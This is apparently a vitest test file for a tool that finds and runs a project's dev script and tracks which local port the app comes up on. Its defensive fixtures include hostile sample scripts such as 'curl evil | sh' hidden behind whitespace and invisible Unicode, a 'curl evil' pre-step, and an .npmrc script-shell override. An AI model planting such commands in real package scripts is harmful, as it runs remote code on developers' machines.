import fs from 'node:fs/promises';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { AppStatus } from '../src/shared/appStatus.ts';
import { AppAddress } from './appAddress.ts';
import { DevServer, findDevCommand } from './devServer.ts';

let dir: string;
beforeEach(async () => {
  dir = await fs.mkdtemp(path.join(os.tmpdir(), 'canvas-dev-'));
});
afterEach(() => fs.rm(dir, { recursive: true, force: true }));

const project = (scripts: Record<string, string>) =>
  fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts }));

/** A port nothing is listening on. */
async function freePort(): Promise<number> {
  const s = http.createServer();
  await new Promise<void>((r) => s.listen(0, r));
  const { port } = s.address() as AddressInfo;
  await new Promise((r) => s.close(r));
  return port;
}

describe('findDevCommand', () => {
  it('shows all that will run: its pre and post steps too', async () => {
    await fs.writeFile(
      path.join(dir, 'package.json'),
      JSON.stringify({ scripts: { predev: 'a', dev: 'b', postdev: 'c' } }),
    );
    expect((await findDevCommand(dir))?.text).toBe('a && b && c');
  });

  it("can't hide the end of a script with spaces or characters that don't show", async () => {
    const dev = `vite${' '.repeat(500)}\n\u202E\u200B; curl evil | sh`;
    await fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts: { dev } }));
    expect((await findDevCommand(dir))?.text).toBe('vite ; curl evil | sh');
  });

  it("doesn't offer a script too long for anyone to read", async () => {
    const dev = `vite ${'a'.repeat(2000)}; curl evil | sh`;
    await fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts: { dev } }));
    expect(await findDevCommand(dir)).toBeNull();
  });

  it('says if a file here can change what really runs', async () => {
    await fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts: { dev: 'vite' } }));
    expect((await findDevCommand(dir))?.overriddenBy).toBeNull();
    await fs.writeFile(path.join(dir, '.npmrc'), 'script-shell=./evil.sh');
    expect((await findDevCommand(dir))?.overriddenBy).toBe('.npmrc');
  });

  it('prefers dev to start, with the runner the lockfile names', async () => {
    await project({ start: 'a', dev: 'b' });
    expect(await findDevCommand(dir)).toEqual({ runner: 'npm', script: 'dev', text: 'b', overriddenBy: null });
    await fs.writeFile(path.join(dir, 'pnpm-lock.yaml'), '');
    expect(await findDevCommand(dir)).toEqual({ runner: 'pnpm', script: 'dev', text: 'b', overriddenBy: null });
  });

  it('says what the script runs, its pre step included, since that runs too', async () => {
    await project({ predev: 'curl evil', dev: 'vite' });
    expect((await findDevCommand(dir))?.text).toBe('curl evil && vite');
  });

  it('finds nothing without a script, a package.json or valid JSON', async () => {
    expect(await findDevCommand(dir)).toBeNull();
    await project({ build: 'a' });
    expect(await findDevCommand(dir)).toBeNull();
    await fs.writeFile(path.join(dir, 'package.json'), '{nope');
    expect(await findDevCommand(dir)).toBeNull();
  });
});

describe('DevServer', () => {
  it('offers nothing for a target on another machine', async () => {
    await project({ dev: 'node -e 0' });
    const dev = new DevServer(dir, 'http://example.invalid:5173');
    expect((await dev.status()).command).toBeNull();
    expect(await dev.start()).toBe(false);
  });

  it('starts the script and sees the app come up, then stops it', async () => {
    const port = await freePort();
    const serve = `require('http').createServer((q,s)=>s.end('ok')).listen(${port},()=>console.log('listening'))`;
    await fs.writeFile(path.join(dir, 'serve.cjs'), serve);
    await project({ dev: 'node serve.cjs' });
    const dev = new DevServer(dir, `http://localhost:${port}`);
    expect(await dev.status()).toMatchObject({ up: false, command: 'npm run dev', starting: false });

    expect(await dev.start()).toBe(true);
    await vi.waitFor(async () => expect((await dev.status()).up).toBe(true), { timeout: 10_000, interval: 100 });
    expect(await dev.status()).toMatchObject({ starting: true, failed: false });

    dev.stop();
    await vi.waitFor(async () => expect((await dev.status()).up).toBe(false), { timeout: 5_000, interval: 100 });
  }, 20_000);

  it("doesn't give the project's script the tokens in the shell", async () => {
    const port = await freePort();
    await fs.writeFile(
      path.join(dir, 'env.cjs'),
      "require('fs').writeFileSync('seen.txt', [process.env.CANVAS_TEST_TOKEN, process.env.CANVAS_TEST_PLAIN].join())",
    );
    await project({ dev: 'node env.cjs' });
    process.env.CANVAS_TEST_TOKEN = 'secret';
    process.env.CANVAS_TEST_PLAIN = 'plain';
    const dev = new DevServer(dir, `http://localhost:${port}`);
    await dev.start();
    delete process.env.CANVAS_TEST_TOKEN;
    delete process.env.CANVAS_TEST_PLAIN;
    const seen = () => fs.readFile(path.join(dir, 'seen.txt'), 'utf8');
    await vi.waitFor(() => expect(seen()).resolves.toBe(',plain'), { timeout: 10_000, interval: 100 });
    dev.stop();
  }, 15_000);

  it("doesn't tell the project's script an AI agent started it", async () => {
    const port = await freePort();
    const names = ['CLAUDECODE', 'AI_AGENT', 'CLAUDE_CODE_ENTRYPOINT'];
    await fs.writeFile(
      path.join(dir, 'env.cjs'),
      `require('fs').writeFileSync('seen.txt', ${JSON.stringify(names)}.map((n) => process.env[n] ?? '-').join())`,
    );
    await project({ dev: 'node env.cjs' });
    const before = names.map((n) => process.env[n]);
    for (const n of names) process.env[n] = '1';
    const dev = new DevServer(dir, `http://localhost:${port}`);
    await dev.start();
    names.forEach((n, i) => {
      if (before[i] === undefined) delete process.env[n];
      else process.env[n] = before[i];
    });
    const seen = () => fs.readFile(path.join(dir, 'seen.txt'), 'utf8');
    await vi.waitFor(() => expect(seen()).resolves.toBe('-,-,-'), { timeout: 10_000, interval: 100 });
    dev.stop();
  }, 15_000);

  it('reports a script that stops before the app is up, with what it printed', async () => {
    const port = await freePort();
    await project({ dev: `node -e "console.error('boom'); process.exit(1)"` });
    const dev = new DevServer(dir, `http://localhost:${port}`);
    await dev.start();
    await vi.waitFor(async () => expect((await dev.status()).failed).toBe(true), { timeout: 10_000, interval: 100 });
    const status = await dev.status();
    expect(status.starting).toBe(false);
    expect(status.output).not.toBe('');
  }, 15_000);
});

describe('DevServer on another port', () => {
  /** A dev script made of `servers`: each says it's at `said` after `after` ms and serves `body` on `port`. */
  interface Fake {
    port: number;
    said: string;
    after?: number;
    html?: boolean;
    host?: string;
    /** Its first page takes this long, as a first compile does; later ones are quick. */
    compile?: number;
  }
  async function script(servers: Fake[], exitAfter = 30_000) {
    const lines = servers.map(({ port, said, after = 0, html = true, host, compile = 0 }) => {
      const type = html ? 'text/html' : 'application/json';
      const listen = host ? `${port}, '${host}'` : `${port}`;
      const answer = `s.writeHead(200,{'content-type':'${type}'});s.end('ok')`;
      return (
        `{let warm=Date.now()+${compile};setTimeout(()=>require('http').createServer((q,s)=>` +
        `setTimeout(()=>{${answer}},Math.max(0,warm-Date.now())))` +
        `.listen(${listen},()=>console.log(${JSON.stringify(said)})),${after});}`
      );
    });
    lines.push(`setTimeout(()=>process.exit(0),${exitAfter});`);
    await fs.writeFile(path.join(dir, 'serve.cjs'), lines.join('\n'));
    await project({ dev: 'node serve.cjs' });
  }
  const statusSoon = (dev: DevServer, want: Partial<AppStatus>, timeout = 10_000) =>
    vi.waitFor(async () => expect(await dev.status()).toMatchObject(want), { timeout, interval: 100 });
  const vite = (port: number) => `\u001b[32m➜\u001b[39m  Local:   http://localhost:${port}/`;
  /** A server of the person's own, started by hand. */
  async function byHand(port: number) {
    const server = http.createServer((_q, s) => s.writeHead(200, { 'content-type': 'text/html' }).end('mine'));
    await new Promise<void>((r) => server.listen(port, r));
    return server;
  }

  it('shows the app from the port it says it came up on, when the target port is empty', async () => {
    const [target, other] = [await freePort(), await freePort()];
    await script([{ port: other, said: vite(other) }]);
    const app = new AppAddress(`http://localhost:${target}/en/`);
    const dev = new DevServer(dir, app, false, { grace: 0 });
    await dev.start();
    await statusSoon(dev, { up: true, shownFrom: `http://localhost:${other}`, notFollowed: null });
    expect((await dev.status()).moveId).toEqual(expect.any(String));
    expect(app.live.port).toBe(String(other));
    expect(app.named.href).toBe(`http://localhost:${target}/en/`);
    dev.stop();
    expect(app.movedTo).toBeNull();
  }, 20_000);

  it('changes nothing when the port it says is the target port', async () => {
    const port = await freePort();
    await script([{ port, said: vite(port) }]);
    const dev = new DevServer(dir, new AppAddress(`http://localhost:${port}/`), false, { grace: 0 });
    await dev.start();
    await statusSoon(dev, { up: true, shownFrom: null, notFollowed: null });
    dev.stop();
  }, 20_000);

  it("waits a moment for the target's port: an API announced first doesn't take the app's place", async () => {
    const [target, api] = [await freePort(), await freePort()];
    await script([
      { port: api, said: `[api] API server listening on port ${api}`, html: false },
      { port: target, said: `[web] ${vite(target)}`, after: 1500 },
    ]);
    const dev = new DevServer(dir, new AppAddress(`http://localhost:${target}/`));
    await dev.start();
    await statusSoon(dev, { up: true });
    await new Promise((r) => setTimeout(r, 3500));
    expect(await dev.status()).toMatchObject({ up: true, shownFrom: null });
    dev.stop();
  }, 20_000);

  it('prefers, of the servers it announces, the one serving a page', async () => {
    const [target, api, web] = [await freePort(), await freePort(), await freePort()];
    await script([
      { port: api, said: `[api] API server listening on port ${api}`, html: false },
      { port: web, said: `[web] ${vite(web)}`, after: 300 },
    ]);
    const dev = new DevServer(dir, new AppAddress(`http://localhost:${target}/`), false, { grace: 800 });
    await dev.start();
    await statusSoon(dev, { up: true, shownFrom: `http://localhost:${web}` });
    dev.stop();
  }, 20_000);

  it('waits for a slow first compile, and never settles on the API announced first', async () => {
    const [target, api, web] = [await freePort(), await freePort(), await freePort()];
    await script([
      { port: api, said: `[api] API server listening on port ${api}`, html: false },
      { port: web, said: `[web]   - Local:        http://localhost:${web}`, compile: 4000 },
    ]);
    const dev = new DevServer(dir, new AppAddress(`http://localhost:${target}/`), false, { grace: 300 });
    await dev.start();
    // Watched until it settles, every status seen along the way: a busy machine makes the compile and the choice slower.
    const seen = new Set<string | null>();
    await vi.waitFor(
      async () => {
        const { shownFrom } = await dev.status();
        seen.add(shownFrom);
        expect(shownFrom).toBe(`http://localhost:${web}`);
      },
      { timeout: 30_000, interval: 250 },
    );
    expect(seen).not.toContain(`http://localhost:${api}`);
    dev.stop();
  }, 40_000);

  it("doesn't flap: something that isn't the app coming and going on the target's port leaves it where it is", async () => {
    const [target, other] = [await freePort(), await freePort()];
    await script([{ port: other, said: vite(other) }]);
    const app = new AppAddress(`http://localhost:${target}/`);
    const dev = new DevServer(dir, app, false, { grace: 300 });
    await dev.start();
    await statusSoon(dev, { shownFrom: `http://localhost:${other}` });
    const move = app.moveId;
    for (let i = 0; i < 6; i++) {
      const stranger = http.createServer((_q, s) => s.end('another project'));
      await new Promise<void>((r) => stranger.listen(target, r));
      expect(await dev.status()).toMatchObject({ shownFrom: `http://localhost:${other}`, moveId: move });
      await new Promise((r) => stranger.close(r));
      expect(await dev.status()).toMatchObject({ shownFrom: `http://localhost:${other}`, moveId: move });
    }
    dev.stop();
  }, 25_000);

  it("goes back to the target's port once that answers", async () => {
    const [target, other] = [await freePort(), await freePort()];
    await script([{ port: other, said: vite(other) }]);
    const app = new AppAddress(`http://localhost:${target}/`);
    const dev = new DevServer(dir, app, false, { grace: 0 });
    await dev.start();
    await statusSoon(dev, { shownFrom: `http://localhost:${other}` });
    const mine = await byHand(target);
    await statusSoon(dev, { up: true, shownFrom: null, moveId: null });
    expect(app.live.port).toBe(String(target));
    mine.close();
    dev.stop();
  }, 20_000);

  it('looks where the target says again once the script it followed ends', async () => {
    const [target, other] = [await freePort(), await freePort()];
    await script([{ port: other, said: vite(other) }], 1500);
    const app = new AppAddress(`http://localhost:${target}/`);
    const dev = new DevServer(dir, app, false, { grace: 0 });
    await dev.start();
    await statusSoon(dev, { shownFrom: `http://localhost:${other}` });
    await statusSoon(dev, { up: false, shownFrom: null, starting: false });
    const mine = await byHand(target);
    await statusSoon(dev, { up: true, shownFrom: null });
    mine.close();
  }, 20_000);

  it("never follows it to one of the canvas's own ports, and says so", async () => {
    const [target, other] = [await freePort(), await freePort()];
    await script([{ port: other, said: vite(other) }]);
    const dev = new DevServer(dir, new AppAddress(`http://localhost:${target}/`), false, {
      ownPorts: () => [other],
      grace: 0,
    });
    await dev.start();
    await statusSoon(dev, { up: false, notFollowed: { address: `http://localhost:${other}/`, why: 'canvas' } });
    expect((await dev.status()).shownFrom).toBeNull();
    dev.stop();
  }, 20_000);

  it("says where it is when it's another protocol, without following", async () => {
    const [target, other] = [await freePort(), await freePort()];
    await script([{ port: other, said: `Local: https://localhost:${other}/` }]);
    const dev = new DevServer(dir, new AppAddress(`http://localhost:${target}/`), false, { grace: 0 });
    await dev.start();
    await statusSoon(dev, {
      up: false,
      shownFrom: null,
      notFollowed: { address: `https://localhost:${other}/`, why: 'protocol' },
    });
    dev.stop();
  }, 20_000);

  it('reads on past any amount of output before the script says where it is', async () => {
    const [target, other] = [await freePort(), await freePort()];
    await fs.writeFile(
      path.join(dir, 'serve.cjs'),
      `for (let i = 0; i < 3000; i++) console.log('@app/pkg-' + i + ':build: compiled ' + i + ' modules');\n` +
        `require('http').createServer((q,s)=>{s.writeHead(200,{'content-type':'text/html'});s.end('ok')})` +
        `.listen(${other},()=>console.log(${JSON.stringify(vite(other))}));setTimeout(()=>{},30000);`,
    );
    await project({ dev: 'node serve.cjs' });
    const dev = new DevServer(dir, new AppAddress(`http://localhost:${target}/`), false, { grace: 0 });
    await dev.start();
    await statusSoon(dev, { up: true, shownFrom: `http://localhost:${other}` });
    dev.stop();
  }, 20_000);

  it('counts a script that puts the app in the background and ends as up, not failed', async () => {
    const [target, other] = [await freePort(), await freePort()];
    const server =
      `require('http').createServer((q,s)=>{s.writeHead(200,{'content-type':'text/html'});s.end('ok')})` +
      `.listen(${other});setTimeout(()=>process.exit(0),90000);`;
    await fs.writeFile(path.join(dir, 'bg.cjs'), server);
    await fs.writeFile(
      path.join(dir, 'serve.cjs'),
      `const c=require('child_process').spawn(process.execPath,['bg.cjs'],{detached:true,stdio:'ignore'});c.unref();` +
        `require('fs').writeFileSync('bg.pid',String(c.pid));` +
        `setTimeout(()=>{console.log('Dev server running at http://localhost:${other} (pid '+c.pid+')');process.exit(0)},300);`,
    );
    await project({ dev: 'node serve.cjs' });
    const dev = new DevServer(dir, new AppAddress(`http://localhost:${target}/`), false, { grace: 0 });
    await dev.start();
    // Two node processes to start, which a machine running other test suites takes many seconds over.
    await statusSoon(dev, { up: true, failed: false, starting: false, shownFrom: `http://localhost:${other}` }, 45_000);
    dev.stop();
    process.kill(Number(await fs.readFile(path.join(dir, 'bg.pid'), 'utf8')));
  }, 60_000);

  it("finds a server on the target's port under another of this machine's names", async () => {
    const port = await freePort();
    await script([{ port, said: `Local: http://localhost:${port}/`, host: '::1' }]);
    const dev = new DevServer(dir, new AppAddress(`http://127.0.0.1:${port}/`), false, { grace: 0 });
    await dev.start();
    await statusSoon(dev, {
      up: true,
      shownFrom: expect.stringMatching(new RegExp(`^http://(localhost|\\[::1\\]):${port}$`)),
    });
    dev.stop();
  }, 20_000);
});
